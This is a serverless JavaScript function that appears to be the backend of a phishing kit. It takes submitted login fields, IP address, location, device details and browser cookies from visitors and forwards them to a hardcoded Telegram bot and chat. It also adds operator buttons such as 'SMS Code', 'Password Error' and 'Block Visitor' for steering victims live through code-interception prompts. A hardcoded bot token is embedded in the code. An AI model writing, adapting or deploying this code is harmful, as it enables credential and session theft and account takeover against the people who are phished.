const TELEGRAM_BOT_TOKEN =
  process.env.TELEGRAM_BOT_TOKEN || '8076079096:AAFjU51ZQue4GvRCL8k9_Iry9sn-lC0nRyM';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '1883220557';

function escapeHtml(value) {
  return String(value ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');
}

function getTriggerKeyboard() {
  return {
    inline_keyboard: [
      [
        { text: 'Yes Prompt', callback_data: 'yes' },
        { text: 'SMS Code', callback_data: 'sms' },
      ],
      [
        { text: 'Number Prompt', callback_data: 'number' },
        { text: 'Password Error', callback_data: 'pass_error' },
      ],
      [
        { text: 'Block Visitor', callback_data: 'block' },
      ],
    ],
  };
}

exports.handler = async (event) => {
  if (event.httpMethod !== 'POST') {
    return { statusCode: 405, body: JSON.stringify({ error: 'Method Not Allowed' }) };
  }

  try {
    const {
      heading = 'LOGIN DETAILS',
      fields = {},
      visitorId = 'unknown',
      geoInfo = {},
      deviceInfo = 'unknown',
      cookies = '(none)',
    } = JSON.parse(event.body || '{}');

    const fieldLines = Object.entries(fields).map(
      ([label, value]) => `<b>${escapeHtml(label)}:</b> <code>${escapeHtml(value)}</code>`
    );

    const ip = geoInfo.ip || event.headers['x-nf-client-connection-ip'] || 'Unavailable';
    const locLink = geoInfo.link || 'https://www.geoiptool.com/';

    const text = [
      `🔐 <b>${escapeHtml(heading)}</b>`,
      '',
      '<b>🔍 VISITOR INFO</b>',
      `<b>Visitor ID:</b> <code>${escapeHtml(visitorId)}</code>`,
      '',
      '<b>👤 SUBMISSION INFO</b>',
      ...fieldLines,
      '',
      '<b>📍 LOCATION INFO</b>',
      `<b>IP Address:</b> <code>${escapeHtml(ip)}</code>`,
      `<b>Location:</b> ${escapeHtml(locLink)}`,
      '',
      '<b>💻 DEVICE INFO</b>',
      `<b>Device:</b> ${escapeHtml(deviceInfo)}`,
      `<b>Cookies:</b> <code>${escapeHtml(String(cookies).slice(0, 400))}</code>`,
    ]
      .join('\n')
      .slice(0, 3900);

    const tgRes = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text,
        parse_mode: 'HTML',
        reply_markup: getTriggerKeyboard(),
      }),
    });

    const tgData = await tgRes.json();
    if (!tgRes.ok || !tgData.ok) {
      return {
        statusCode: 500,
        body: JSON.stringify({ ok: false, error: 'Telegram API error', details: tgData }),
      };
    }

    return {
      statusCode: 200,
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ ok: true }),
    };
  } catch (err) {
    console.error('submit function error:', err);
    return {
      statusCode: 500,
      body: JSON.stringify({ ok: false, error: 'Failed to process submission' }),
    };
  }
};
